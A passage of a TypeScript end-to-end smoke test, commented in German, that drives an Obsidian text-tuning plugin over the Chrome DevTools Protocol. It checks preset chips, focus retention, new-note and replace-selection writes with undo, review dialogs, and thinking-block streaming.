  // B5b/B6b aus den Pruefbildern des Nachlaufs (Welle 37): vor der ersten Runde stand „Refine this result“ auf dem Knopf, und ein Preset-Klick
  // zeichnete Station 3 erst beim naechsten Lauf neu (der Rahmen vergleicht die Sitzung feldweise, eine Kopie gleichen Inhalts zeichnet nichts).
  const sendText = ((await text(cdp, ".okit-prompt-panel-send")) ?? "").trim();
  record("B5b Sendeknopf heisst vor der ersten Runde Tune (nicht Refine this result)", sendText === "Tune", `Knopf „${sendText}“, Quelle Notiz, ${await cdp.evaluate<number>(`return ${SITZUNG}.rounds.rounds.length;`)} Runden`);
  const presetIdx = await cdp.evaluate<number>(`return [...document.querySelectorAll(".lt-preset-chip")].findIndex((b) => (b.textContent || "").trim() === "Maximum clarity");`);
  if (presetIdx < 0) {
    nichtGemessen("B6b Preset-Klick zeichnet Chip und Regler sofort neu", "Chip „Maximum clarity“ nicht gefunden");
  } else {
    await clickReal(cdp, `document.querySelectorAll(".lt-preset-chip")[${presetIdx}]`);
    const neu = await pollUntil<{ aktiv: string; werte: string[] }>(cdp, `
      const aktiv = document.querySelector(".lt-preset-chip.is-active");
      const werte = [...document.querySelectorAll(".lt-dial-input")].map((i) => i.value);
      return aktiv && (aktiv.textContent || "").trim() === "Maximum clarity" ? { aktiv: aktiv.textContent.trim(), werte } : null;
    `, 2000, 100);
    const st = neu ?? await cdp.evaluate<{ aktiv: string; werte: string[] }>(`return { aktiv: (document.querySelector(".lt-preset-chip.is-active")?.textContent || "keiner").trim(), werte: [...document.querySelectorAll(".lt-dial-input")].map((i) => i.value) };`);
    record("B6b Preset-Klick zeichnet Chip und Regler sofort neu", neu !== null && neu.werte.every((w) => w !== "0"), `aktiv „${st.aktiv}“, Regler ${st.werte.join("/")} (innerhalb 2 s nach dem Klick, ohne Lauf)`);
    // Zurueck auf Neutral, damit B7 und die Folgepunkte vom Ausgangszustand ausgehen.
    await clickReal(cdp, `document.querySelectorAll(".lt-preset-chip")[0]`);
    await new Promise((r) => setTimeout(r, 300));
  }
  await cdp.evaluate(`const i = document.querySelectorAll(".lt-dial-input")[2]; i.value = "2"; i.dispatchEvent(new Event("input", { bubbles: true })); return { ok: true };`);
  // Gemessen wird der TEXT, nicht die Existenz: der Marker ist seit dem Fokus-Fix ein fester
  // Platzhalter im DOM (ein Reglerzug schaltet ihn um, ohne die Zeile neu zu bauen — sonst
  // zoege er den gegriffenen Regler unter dem Zeiger weg). Eine Zaehlung waere seitdem immer 1
  // und damit ein Pruefpunkt, der nichts mehr misst.
  const marker = (await text(cdp, ".lt-preset-custom")) ?? "";
  record("B7 Preset zeigt (angepasst)", (await count(cdp, ".lt-preset-custom")) === 1 && marker !== "", `Marker-Text ${JSON.stringify(marker)}`);

  // B12: Speichern-Knopf → Kit-Dialog (promptText, seit Welle 38 statt des eigenen PresetNameModal) → Name tippen, bestaetigen → Chip mit dem Namen da, in den Einstellungen gespeichert.
  // Danach raeumt der Punkt das Preset wieder ab (Einstellungen und Zeile), damit B3 im naechsten Lauf weiter vier Chips zaehlt.
  {
    const NAME_B12 = "B12 Preset speichern: der Kit-Dialog promptText fragt den Namen, der neue Chip steht danach in der Zeile";
    const SMOKE_PRESET = "Smoke-Preset";
    try {
      await clickReal(cdp, `document.querySelector(".lt-preset-save")`);
      const feld = await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".modal .okit-prompt-field") ? { ok: true } : null;`, 3000, 100);
      if (feld === null) {
        record(NAME_B12, false, "kein Dialog mit .okit-prompt-field nach dem Klick auf Speichern");
      } else {
        const r = await cdp.evaluate<{ chip: boolean; gespeichert: boolean; dialogZu: boolean }>(`
          const f = document.querySelector(".modal .okit-prompt-field");
          f.value = ${JSON.stringify(SMOKE_PRESET)};
          f.dispatchEvent(new Event("input", { bubbles: true }));
          const ok = document.querySelector(".modal .modal-button-container button.mod-cta");
          ok.click();
          for (let i = 0; i < 20 && document.querySelector(".modal .okit-prompt-field"); i++) await new Promise((r) => setTimeout(r, 100));
          await new Promise((r) => setTimeout(r, 300));
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return {
            chip: [...document.querySelectorAll(".lt-preset-chip")].some((c) => (c.textContent || "").trim() === ${JSON.stringify(SMOKE_PRESET)}),
            gespeichert: p.settings.userPresets.some((x) => x.name === ${JSON.stringify(SMOKE_PRESET)}),
            dialogZu: !document.querySelector(".modal .okit-prompt-field"),
          };
        `);
        record(NAME_B12, r.chip && r.gespeichert && r.dialogZu, `Dialog zu ${r.dialogZu}, Chip „${SMOKE_PRESET}“ ${r.chip ? "da" : "fehlt"}, in den Einstellungen ${r.gespeichert ? "gespeichert" : "fehlt"}`);
      }
    } catch (e) {
      record(NAME_B12, false, `Fehler: ${(e as Error).message}`);
    } finally {
      await cdp.evaluate(`
        document.querySelectorAll(".modal-container").forEach((m) => m.querySelector(".modal-close-button")?.click());
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.userPresets = p.settings.userPresets.filter((x) => x.name !== ${JSON.stringify(SMOKE_PRESET)});
        await p.saveSettings();
        p.panel()?.refreshControls();
        return { ok: true };
      `).catch(() => null);
    }
  }

  const klick8 = await waehleQuelle(cdp, 2);
  const ta = await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".lt-freetext") ? { ok: true } : null;`, 3000, 200);
  record("B8 Textfeld-Quelle zeigt Textarea", ta !== null, `${ta !== null ? ".lt-freetext da" : "fehlt"}${klick8}`);

  // B10 — Pflicht-Punkt (a) aus dem Skill `gui-smoke-setup` § 3a, Anlassfall war genau
  // dieses Plugin: ein `selectionchange`-Handler loeste ein Voll-Neuzeichnen aus, die
  // Textarea wurde als DOM-Knoten ersetzt, der Fokus fiel auf `<body>` — der Nutzer verlor
  // bei jedem Tastendruck den Cursor.
  if (ta === null) {
    nichtGemessen("B10 Tippen ins Textfeld behaelt den Fokus", "ohne .lt-freetext (B8 rot) ist der Punkt gegenstandslos");
  } else {
    zeichnePflicht(pflichtBilanz, "B10 Tippen ins Textfeld behaelt den Fokus", await messeFokusErhalt(cdp, { selector: ".lt-freetext" }));
    // B10b — Gegenprobe (Baustein `gegenprobeFokus`, vorher lokal): ein Neuzeichnen, das dem Feld den Fokus nimmt, MUSS die Messung rot machen.
    zeichnePflicht(pflichtBilanz, "B10b Gegenprobe: ein Neuzeichnen mit Fokusverlust macht B10 rot", await gegenprobeFokus(cdp, { selector: ".lt-freetext" }));
  }

  // Ohne Markdown-Ansicht nicht abbrechen: die folgenden Punkte sollen trotzdem messen.
  if (!(await cdp.evaluate<boolean>(`return app.workspace.getLeavesOfType("markdown").length > 0;`))) {
    nichtGemessen("B9 Lesemodus blockiert die Quelle", "keine Markdown-Ansicht offen");
    return;
  }

  // Lesemodus blockiert Markierung/Notiz.
  await waehleQuelle(cdp, 1);
  await cdp.evaluate(`const v = app.workspace.getLeavesOfType("markdown")[0].view; await v.setState({ ...v.getState(), mode: "preview" }, { history: false }); app.workspace.trigger("active-leaf-change"); return { ok: true };`);
  const blocked = await pollUntil<{ ok: boolean }>(cdp, `const el = document.querySelector(".lt-source-line"); return el && el.classList.contains("is-blocked") ? { ok: true } : null;`, 5000, 250);
  record("B9 Lesemodus blockiert die Quelle", blocked !== null, blocked !== null ? "is-blocked gesetzt" : (await text(cdp, ".lt-source-line")) ?? "keine Zeile");
  await cdp.evaluate(`const v = app.workspace.getLeavesOfType("markdown")[0].view; await v.setState({ ...v.getState(), mode: "source" }, { history: false }); app.workspace.trigger("active-leaf-change"); return { ok: true };`);
}

/** Text der aktiven Runde aus dem Halter (das, was ein Schreibweg schreibt), `null` ohne Runde. */
async function aktiveAusgabe(cdp: Cdp): Promise<string | null> {
  return (await cdp.evaluate<{ t: string | null }>(`
    const r = app.plugins.plugins[${q(PLUGIN_ID)}].host.session().rounds;
    return { t: r.active >= 0 ? r.rounds[r.active].output : null };
  `)).t;
}

/** C4 — „Neue Notiz“ (Kit 0.111.0, `where: "note"`): eigener Lauf auf der Notiz, dann der Knopf. Gemessen: Datei `<Quelle> (tuned).md` im Ordner der Einstellung, Inhalt genau
 *  die Ausgabe der aktiven Runde, das aktive Blatt zeigt sie (neuer Tab), die Quellnotiz ist unveraendert. Die angelegte Notiz wird danach geloescht. */
async function pruefeNeueNotiz(cdp: Cdp): Promise<void> {
  const name = "C4 Neue Notiz legt die Notiz im Ordner der Einstellung an, Inhalt ist das Ergebnis, sie oeffnet in einem neuen Tab, die Quellnotiz bleibt unberuehrt";
  let angelegt: string | null = null;
  try {
    const vorab = await schliesseOffeneDialoge(cdp);
    const ok = await laufeTune(cdp);
    const ausgabe = await aktiveAusgabe(cdp);
    if (!ok || ausgabe === null) { nichtGemessen(name, `Lauf vor „New note“ nicht gruen (Status ${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"})`); return; }
    const vor = await cdp.evaluate<{ quelle: string; ordner: string; tabs: number }>(`
      return { quelle: await app.vault.read(app.vault.getAbstractFileByPath(${q(NOTE)})), ordner: app.plugins.plugins[${q(PLUGIN_ID)}].settings.newNoteFolder, tabs: app.workspace.getLeavesOfType("markdown").length };
    `);
    const ordner = vor.ordner.replace(/^\/+|\/+$/g, "");
    const soll = `${ordner === "" ? "" : `${ordner}/`}${NOTE.replace(/\.md$/, "")} (tuned).md`;
    const frei = await cdp.evaluate<{ da: boolean; frei: boolean }>(`const b = ${weg("New note")}; return { da: !!b, frei: !!b && !b.disabled };`);
    if (!frei.frei) { record(name, false, `Knopf „New note“ da=${frei.da}, frei=${frei.frei}, Status „${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}“${vorab}`); return; }
    await clickReal(cdp, weg("New note"));
    const da = await pollUntil<{ inhalt: string; aktiv: string; tabs: number }>(cdp, `
      const f = app.vault.getAbstractFileByPath(${q(soll)});
      if (!f) return null;
      const aktiv = app.workspace.getMostRecentLeaf(app.workspace.rootSplit)?.view?.file?.path ?? "";
      if (aktiv !== ${q(soll)}) return null;
      return { inhalt: await app.vault.read(f), aktiv, tabs: app.workspace.getLeavesOfType("markdown").length };
    `, 10_000, 250);
    if (da === null) {
      const gefunden = await cdp.evaluate<{ p: string[] }>(`return { p: app.vault.getMarkdownFiles().map((f) => f.path).filter((x) => x.includes("(tuned)")) };`);
      record(name, false, `keine Notiz ${soll} im aktiven Tab (gefunden: ${gefunden.p.join(", ") || "keine"}); Status „${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}“`);
      return;
    }
    angelegt = soll;
    const quelleNach = (await cdp.evaluate<{ t: string }>(`return { t: await app.vault.read(app.vault.getAbstractFileByPath(${q(NOTE)})) };`)).t;
    const inhaltOk = da.inhalt === ausgabe;
    record(name, inhaltOk && da.tabs === vor.tabs + 1 && quelleNach === vor.quelle,
      `${soll}: Inhalt ${inhaltOk ? "= Ausgabe der Runde" : `WEICHT AB (${da.inhalt.length} statt ${ausgabe.length} Zeichen)`}, aktiver Tab ${da.aktiv}, Tabs ${vor.tabs} → ${da.tabs}, Quellnotiz ${quelleNach === vor.quelle ? "unveraendert" : "VERAENDERT"}${vorab}`);
  } catch (e) {
    nichtGemessen(name, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    // Zurueck auf die Quellnotiz im Hauptbereich, die neue Notiz weg: C12 und alles danach arbeiten auf ${NOTE}.
    await cdp.evaluate(`
      for (const l of app.workspace.getLeavesOfType("markdown")) if (l.view.file?.path === ${q(angelegt ?? "")}) l.detach();
      const f = ${angelegt === null ? "null" : `app.vault.getAbstractFileByPath(${q(angelegt)})`};
      if (f) await app.vault.delete(f);
      const leaf = app.workspace.getLeavesOfType("markdown").find((l) => l.view.file?.path === ${q(NOTE)});
      if (leaf) app.workspace.setActiveLeaf(leaf, { focus: true });
      return { ok: true };
    `).catch(() => null);
  }
}

/** C12 — „Markierung ersetzen“ (Kit 0.111.0, Ziel `selection`): ein Satz in der Mitte der Notiz markiert, Quelle „Selection“, Lauf, Knopf. Gemessen: nur die Spanne
 *  ist ersetzt (Zeilen davor und danach gleich), danach nimmt Cmd+Z als echte Taste im Editor genau das zurueck. Die Notiz stellt das `finally` von Teil C zurueck. */
async function pruefeMarkierungErsetzen(cdp: Cdp): Promise<void> {
  const name = "C12 Markierung ersetzen schreibt nur die markierte Spanne, Cmd+Z (echte Taste) im Editor nimmt es zurueck";
  const SATZ = "Could you maybe send the report by Friday?";
  const VORHER = `---\ntype: draft\n---\nErste Zeile bleibt.\n${SATZ}\nLetzte Zeile bleibt.`;
  try {
    const vorab = await schliesseOffeneDialoge(cdp);
    await cdp.evaluate(`
      const leaf = app.workspace.getLeavesOfType("markdown").find((l) => l.view.file?.path === ${q(NOTE)});
      app.workspace.setActiveLeaf(leaf, { focus: true });
      const ed = leaf.view.editor;
      ed.setValue(${q(VORHER)});
      ed.setSelection({ line: 4, ch: 0 }, { line: 4, ch: ${SATZ.length} });
      app.workspace.trigger("active-leaf-change");
      return { ok: true };
    `);
    await waehleQuelle(cdp, 0);
    const bereit = await pollUntil<{ ok: boolean }>(cdp, `const b = ${weg("Replace selection")}; return b ? { ok: true } : null;`, 5000, 250);
    if (bereit === null) { nichtGemessen(name, `kein Knopf „Replace selection“ nach Markierung und Quelle „Selection“ (Kopf „${(await text(cdp, ".okit-prompt-panel-header")) ?? "?"}“)${vorab}`); return; }
    const ok = await laufeTune(cdp);
    const ausgabe = await aktiveAusgabe(cdp);
    if (!ok || ausgabe === null) { nichtGemessen(name, `Lauf auf der Markierung nicht gruen (Status ${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"})`); return; }
    const soll = VORHER.replace(SATZ, ausgabe);
    await clickReal(cdp, weg("Replace selection"));
    const dialog = await bedienePruefdialog(cdp, "apply");
    const nach = await pollUntil<{ t: string }>(cdp, `const t = app.workspace.getLeavesOfType("markdown").find((l) => l.view.file?.path === ${q(NOTE)}).view.editor.getValue(); return t !== ${q(VORHER)} ? { t } : null;`, 10_000, 250);
    if (nach === null || nach.t !== soll) {
      record(name, false, `${nach === null ? `Notiz unveraendert; Status „${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"}“` : `geschrieben, aber nicht nur die Spanne: ${JSON.stringify(nach.t.slice(0, 160))}`}; ${dialog.ist}${vorab}`);
      return;
    }
    // Cmd+Z als echte Taste im Editor (keyDown mit Meta, Befehl „undo“ wie in Chromium auf macOS).
    await cdp.evaluate(`app.workspace.getLeavesOfType("markdown").find((l) => l.view.file?.path === ${q(NOTE)}).view.editor.focus(); return { ok: true };`);
    await cdp.send("Input.dispatchKeyEvent", { type: "rawKeyDown", key: "z", code: "KeyZ", windowsVirtualKeyCode: 90, modifiers: 4, commands: ["undo"] });
    await cdp.send("Input.dispatchKeyEvent", { type: "keyUp", key: "z", code: "KeyZ", windowsVirtualKeyCode: 90, modifiers: 4 });
    const zurueck = await pollUntil<{ t: string }>(cdp, `const t = app.workspace.getLeavesOfType("markdown").find((l) => l.view.file?.path === ${q(NOTE)}).view.editor.getValue(); return t === ${q(VORHER)} ? { t } : null;`, 5000, 250);
    record(name, dialog.ok && zurueck !== null, `${dialog.ist}${vorab}; Spanne ersetzt (${SATZ.length} → ${ausgabe.length} Zeichen, Zeilen davor und danach gleich); Cmd+Z ${zurueck !== null ? "stellt den Text wieder her" : "nahm NICHTS zurueck"}`);
  } catch (e) {
    nichtGemessen(name, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    await waehleQuelle(cdp, 1).catch(() => "");
  }
}

/** Dialoge liegen im aktiven Dokument; nach den Einstellungen ist das nicht immer das Hauptfenster (siehe P2). Deshalb in beiden suchen und mit `.click()` bedienen. */
const DOKS = `const docs = [...new Set([document, typeof activeDocument !== "undefined" ? activeDocument : document])];`;

/** Offene Dialoge schliessen, damit ein haengengebliebener Dialog nicht die folgenden Punkte mit rot macht. Liefert, was offen war (fuer den Detailtext). */
async function schliesseOffeneDialoge(cdp: Cdp): Promise<string> {
  const { n } = await cdp.evaluate<{ n: number }>(`${DOKS}
    const offen = docs.flatMap((d) => [...d.querySelectorAll(".modal-container .modal")]);
    for (const m of offen) m.querySelector(".modal-close-button")?.click();
    return { n: offen.length };`);
  if (n === 0) return "";
  await pollUntil<{ ok: boolean }>(cdp, `${DOKS} return docs.some((d) => d.querySelector(".modal-container .modal")) || app.plugins.plugins[${q(PLUGIN_ID)}].host.busy() ? null : { ok: true };`, 5000, 200);
  return ` [vorab ${n} offene(n) Dialog(e) geschlossen]`;
}

/** Den Dialog „Review changes“ wie ein Nutzer bedienen: `apply` = „Apply all“ (nur wenn alles angenommen ist), `cancel` = „Cancel“. `ok` heisst: Dialog kam, Knopf gedrueckt, Dialog wieder zu. */
async function bedienePruefdialog(cdp: Cdp, aktion: "apply" | "cancel"): Promise<{ ok: boolean; ist: string }> {
  const da = await pollUntil<{ knoepfe: string }>(cdp, `${DOKS}
    for (const d of docs) { const m = d.querySelector(".okit-change-review-modal"); if (m) return { knoepfe: [...m.querySelectorAll(".modal-button-container button")].map((b) => b.textContent.trim() + (b.disabled ? " (gesperrt)" : "")).join(" | ") }; }
    return null;`, 5000, 200);
  if (da === null) return { ok: false, ist: "kein Dialog „Review changes“" };
  const muster = aktion === "apply" ? "^(Apply all|Alles übernehmen)$" : "^(Cancel|Abbrechen)$";
  const { geklickt } = await cdp.evaluate<{ geklickt: boolean }>(`${DOKS}
    const b = docs.flatMap((d) => [...d.querySelectorAll(".okit-change-review-modal .modal-button-container button")]).find((x) => new RegExp(${q(muster)}).test(x.textContent.trim()) && !x.disabled);
    b?.click();
    return { geklickt: !!b };`);
  const zu = geklickt && (await pollUntil<{ ok: boolean }>(cdp, `${DOKS} return docs.some((d) => d.querySelector(".okit-change-review-modal")) || app.plugins.plugins[${q(PLUGIN_ID)}].host.busy() ? null : { ok: true };`, 5000, 200)) !== null;
  return { ok: zu, ist: `Dialog mit „${da.knoepfe}“, ${aktion === "apply" ? "Alles uebernehmen" : "Abbrechen"} ${geklickt ? (zu ? "gedrueckt, Dialog zu" : "gedrueckt, Dialog BLIEB offen") : "NICHT drueckbar"}` };
}

/** Einen Tune-Lauf ausloesen und auf seinen Endzustand warten. `false` = nicht gruen geworden. */
async function laufeTune(cdp: Cdp, waehrendDesLaufs?: () => Promise<void>): Promise<boolean> {
  await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
  if (waehrendDesLaufs) await waehrendDesLaufs();
  const done = await pollUntil<{ ok: boolean }>(cdp, `const s = document.querySelector(".okit-prompt-panel-status"); return s && (s.classList.contains("is-ok") || s.classList.contains("is-error")) ? { ok: true } : null;`, 120_000, 1000);
  return done !== null && (await hasClass(cdp, ".okit-prompt-panel-status", "is-ok"));
}

/** Denken fuer C8 einschalten: `request.thinking.transform` auf eine Stufe (die Profile, nicht das Altfeld `suppressThinking`,
 *  das `loadSettings` beim Laden loescht und zur Laufzeit niemand liest — mit ihm lief C8 gegen ein echtes Modell ohne Denken).
 *  Der Vorwert bleibt im Fenster, damit auch ein Abbruch ihn nicht verliert. */
async function schalteDenkenAn(cdp: Cdp): Promise<void> {
  await cdp.evaluate(`
    const p = app.plugins.plugins[${q(PLUGIN_ID)}];
    if (!("__ltDenkVorwert" in window)) window.__ltDenkVorwert = { had: "transform" in p.settings.request.thinking, value: p.settings.request.thinking.transform };
    p.settings.request.thinking.transform = "low";
    await p.saveSettings?.();
    return { ok: true };
  `);
}

async function stelleDenkenZurueck(cdp: Cdp): Promise<void> {
  await cdp.evaluate(`
    const p = app.plugins.plugins[${q(PLUGIN_ID)}];
    const v = window.__ltDenkVorwert;
    if (v) { if (v.had) p.settings.request.thinking.transform = v.value; else delete p.settings.request.thinking.transform; delete window.__ltDenkVorwert; }
    await p.saveSettings?.();
    return { ok: true };
  `);
}

/** C8 — der gemeldete Fehler 3: erscheint der Gedanken-Block WAEHREND des Streams oder erst
 *  danach?
 *
 *  Ein eigener, absichtlich ABGEBROCHENER Lauf. Der erste Entwurf hat die Messung in den
 *  zweiten Lauf gefaltet, um Zeit zu sparen — das ging schief und ist der Grund, warum es
 *  hier steht: mit eingeschaltetem Denken ueberschritt derselbe Lauf die 120-s-Grenze,
 *  `laufeTune` gab auf, und C3/C4 klickten danach auf Knoepfe, die waehrend eines laufenden
 *  Streams gesperrt sind. Zwei rote und ein uebersprungener Punkt aus einer Zeitersparnis.
 *  Sobald der Block steht, ist die Frage beantwortet — der Rest des Laufs kostet nur noch
 *  Minuten, deshalb der Abbruch. */
const C8C = "C8c Denkblock kopierbar: der Knopf legt den Denktext in die Zwischenablage, der Block klappt nicht um";
const C8D = "C8d Gegenprobe: lehnt die Zwischenablage ab, quittiert der Knopf nicht";

/** C8c/C8d — der Kopier-Knopf am Gedankenblock (Kit 0.63.0): die Messung steht zentral in `pflichtpunkte.ts` (`messeDenkblockKopierbar`, mit Gegenprobe).
 *  Das Plugin vendort `stream-area` ab Kit 0.63.0, der Knopf ist also Pflicht (`erwartetKnopf`): fehlt er, ist der Punkt rot statt „nichts gemessen“. */
async function pruefeDenkblockKopierbar(cdp: Cdp, blockDa: boolean): Promise<void> {
  if (!blockDa) {
    const grund = "C8 hat keinen Gedanken-Block waehrend des Streams beobachtet";
    nichtGemessen(C8C, grund);
    nichtGemessen(C8D, grund);
    return;
  }
  zeichneDenkblock(pflichtBilanz, { kopie: C8C, gegen: C8D }, await messeDenkblockKopierbar(cdp, { block: ".okit-stream-reasoning", knopf: ".okit-stream-reasoning-copy", erwartetKnopf: true }));
}

async function pruefeGedanken(cdp: Cdp): Promise<void> {
  await cdp.evaluate(`app.workspace.trigger("active-leaf-change"); return { ok: true };`);
  const bereit = await pollUntil<{ ok: boolean }>(cdp, `const b = document.querySelector(".okit-prompt-panel-send"); return b && !b.disabled ? { ok: true } : null;`, 5000, 250);
  if (bereit === null) {
    nichtGemessen("C8 Gedanken-Block waehrend des Streams", `Vorbedingung fehlt: .okit-prompt-panel-send ist nicht bedienbar (Quelle: ${(await text(cdp, ".lt-source-line")) ?? "?"})`);
    nichtGemessen("C8b Gedanken-Text waechst waehrend des Streams", "C8 war nicht messbar (.okit-prompt-panel-send nicht bedienbar)");
    nichtGemessen(C8C, "C8 war nicht messbar (.okit-prompt-panel-send nicht bedienbar)");
    nichtGemessen(C8D, "C8 war nicht messbar (.okit-prompt-panel-send nicht bedienbar)");
    return;
  }
  await schalteDenkenAn(cdp);
  setzeStubModus("denken");
  await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
  const beob = await pollUntil<{ block: boolean; laenge: number }>(cdp, `
    const s = document.querySelector(".okit-prompt-panel-status");
    const d = document.querySelector(".okit-stream-reasoning");
    if (d && s && s.classList.contains("is-checking")) return { block: true, laenge: (d.querySelector("pre") || { textContent: "" }).textContent.length };
    if (s && !s.classList.contains("is-checking")) return { block: false, laenge: 0 };
    return null;
  `, 60_000, 250);
  // C8b — der Denk-Text WAECHST im Strom (der Block steht nicht nur da): erst die Laenge jetzt, dann eine groessere, solange noch gestreamt wird.
  if (beob?.block === true) {
    const a = (await cdp.evaluate<{ n: number }>(`const pre = document.querySelector(".okit-stream-reasoning pre"); return { n: pre ? pre.textContent.length : 0 };`)).n;
    const b = await pollUntil<{ n: number; laeuft: boolean }>(cdp, `
      const pre = document.querySelector(".okit-stream-reasoning pre");
      const s = document.querySelector(".okit-prompt-panel-status");
      const n = pre ? pre.textContent.length : 0;
      return n > ${a} ? { n, laeuft: !!s && s.classList.contains("is-checking") } : null;
    `, 5000, 150);
    record("C8b Gedanken-Text waechst waehrend des Streams", b !== null && b.laeuft, b === null ? `die Laenge blieb in 5 s bei ${a} Zeichen` : `${a} → ${b.n} Zeichen, .okit-prompt-panel-status stand dabei ${b.laeuft ? "auf is-checking" : "NICHT mehr auf is-checking"}`);
  } else {
    nichtGemessen("C8b Gedanken-Text waechst waehrend des Streams", "C8 hat keinen Gedanken-Block waehrend des Streams beobachtet — ohne Block gibt es nichts, das wachsen koennte");
  }
  await pruefeDenkblockKopierbar(cdp, beob?.block === true);
  // Abbrechen: der Rahmen hat dafuer einen eigenen Knopf (`.okit-prompt-panel-stop`, sichtbar nur im Lauf).
  if (await hasClass(cdp, ".okit-prompt-panel-status", "is-checking")) {
    await clickReal(cdp, `document.querySelector(".okit-prompt-panel-stop")`);
    await pollUntil<{ ok: boolean }>(cdp, `const s = document.querySelector(".okit-prompt-panel-status"); return s && !s.classList.contains("is-checking") ? { ok: true } : null;`, 20_000, 500);
  }
  setzeStubModus("kurz");
  const danach = (await count(cdp, ".okit-stream-reasoning")) > 0;
  if (beob?.block === true) {
    record("C8 Gedanken-Block waehrend des Streams", true, `.okit-stream-reasoning stand mit ${beob.laenge} Zeichen da, waehrend .okit-prompt-panel-status auf is-checking stand`);
  } else if (!danach) {
    // Zwei sehr verschiedene Gruende landen sonst unter derselben Ueberschrift: „das Modell
    // denkt nicht" und „der Lauf ist gescheitert, bevor ein Gedanke kommen konnte" (Netzfehler,
    // 400, Timeout). Der Beobachtungs-Poll gibt in beiden Faellen `{block:false}` zurueck.
    // Eine Modelleigenschaft zu melden, wo ein Endpunktfehler vorlag, ist genau die Sorte
    // Skip-Grund, gegen die CORE-TEST-19 steht.
    if (await hasClass(cdp, ".okit-prompt-panel-status", "is-error")) {
      nichtGemessen("C8 Gedanken-Block waehrend des Streams", `Lauf gescheitert, bevor ein Gedanke kam: ${(await text(cdp, ".okit-prompt-panel-status .okit-status-label")) ?? "?"}`);
    } else {
      nichtGemessen("C8 Gedanken-Block waehrend des Streams", "das gewaehlte Modell lieferte keinen Gedankenstrom (kein reasoning_content) — ohne einen ist der Punkt nicht messbar");
    }
  } else {
    record("C8 Gedanken-Block waehrend des Streams", false, ".okit-stream-reasoning erschien ERST nach dem Lauf — das ist der gemeldete Fehler 3");
  }
}

/** Die Punkte, die ein Ergebnis VORAUSSETZEN — eine Liste, zwei Verwendungen (kein
 *  Endpunkt / kein Ergebnis). Zwei getrennte Listen liefen beim naechsten neuen Punkt
 *  auseinander, und ein vergessener Name faellt nirgends auf: er waere schlicht nicht im
 *  Protokoll, und „nicht gemessen" saehe aus wie „nicht noetig". */
const C_AUSGAENGE = [
  "C2 Kopieren freigegeben", "C3 Notiz ersetzen fragt mit „Review changes“: Abbrechen schreibt nichts, Alles uebernehmen ersetzt den Body, Frontmatter bleibt, Schnappschuss liegt im Plugin-Ordner", "C4 Neue Notiz legt die Notiz im Ordner der Einstellung an, Inhalt ist das Ergebnis, sie oeffnet in einem neuen Tab, die Quellnotiz bleibt unberuehrt", "C12 Markierung ersetzen schreibt nur die markierte Spanne, Cmd+Z (echte Taste) im Editor nimmt es zurueck",
  "C6 Logbuch anlegen und anhaengen", "C7 Notiz ersetzen lehnt ab, wenn der Body seit dem Lauf geaendert wurde, und nennt den Grund",
  "C8 Gedanken-Block waehrend des Streams",
  "C8b Gedanken-Text waechst waehrend des Streams",
  "C8c Denkblock kopierbar: der Knopf legt den Denktext in die Zwischenablage, der Block klappt nicht um",
  "C8d Gegenprobe: lehnt die Zwischenablage ab, quittiert der Knopf nicht",
  "C9 jedes Bedienelement ist erreichbar (natuerliche Hoehe)",
  "C9b jedes Bedienelement ist erreichbar (kurzes Panel, 420 px)",
  "C9c Gegenprobe: ohne Rollbalken wird etwas unerreichbar",
  "C9d Quell-Textfeld und Regler erreichbar (Quelle Textfeld)",
  "C10 Verwerfen fragt nach und raeumt die Runden",
];
// B11 haengt am ERSTEN Lauf, nicht an dessen Ergebnis: er wird gemessen, sobald der Lauf
// endet — auch wenn er scheitert, denn der Schluss-Draw laeuft in beiden Faellen. Er gehoert
// deshalb NICHT in C_AUSGAENGE (dort wuerde er zusaetzlich als uebersprungen gefuehrt und
// stuende doppelt im Protokoll), wohl aber in C_NAMEN: ohne Endpunkt gibt es keinen Lauf.
const C_NAMEN = ["C5 is-checking animiert", "C11 Panel folgt dem Strom", "C11b Hochscrollen im Strom wird respektiert", "C1 Stream liefert Ergebnis", "B11 Tippen ueberlebt das Ende eines Laufs", "B11b Quelltextfeld ist im Lauf gesperrt (Station 3) und danach frei, mit unveraendertem Inhalt", ...C_AUSGAENGE];

/** C9 — Pflicht-Punkt (b) aus dem Skill `gui-smoke-setup` § 3a, seit 2026-09-11 mit neuer
 *  Frage: **ist jedes Bedienelement ERREICHBAR?**
 *
 *  Bis dahin lautete sie „wird etwas verdeckt?", weil das Panel seine Hoehe aufteilte und
 *  nur die Vorschau rollte — ein Knopf konnte unter einem ueberlaufenden Bereich
 *  verschwinden. Das Panel ist jetzt EIN Rollbereich: nichts wird mehr verdeckt oder
 *  abgeschnitten, dafuer steht vieles ausserhalb des Sichtfensters. „Nicht sichtbar" ist
 *  damit kein Fehler mehr — „nicht erreichbar" schon. Gemessen wird deshalb je Element:
 *  hinscrollen (`scrollIntoView`), dann `elementFromPoint` auf seine Mitte. Trifft es sich
 *  selbst, ist es bedienbar.
 *
 *  Geprueft werden nicht nur die Knoepfe: auch das Quell-Textfeld (`.lt-freetext`, nur bei
 *  Quelle „Textfeld" im DOM) und der erste Regler — die waren es, die in der alten
 *  Aufteilung bei 420 px Panelhoehe unerreichbar wurden.
 *
 *  ⚠️ Der Punkt ist wertlos, solange das Panel nicht UEBERLAEUFT (CORE-TEST-01).
 *  Das Ergebnis eines Smoke-Laufs ist dafuer zu kurz — deshalb wird der Bereich vorher
 *  aufgefuellt und die Vorbedingung im Detailtext mitgemeldet, damit sichtbar bleibt, ob
 *  der Punkt ueberhaupt haette rot werden koennen.
 *
 *  Gemessen wird in ZWEI Lagen: natuerliche Panelhoehe (C9) und kuenstlich auf 420 px
 *  gedrueckte Leaf-Hoehe (C9b). Eine einzelne Hoehe misst nur den Rechner, auf dem sie
 *  lief; die zweite Lage kostet vier Zeilen und deckt den geteilten Seitenbereich ab.
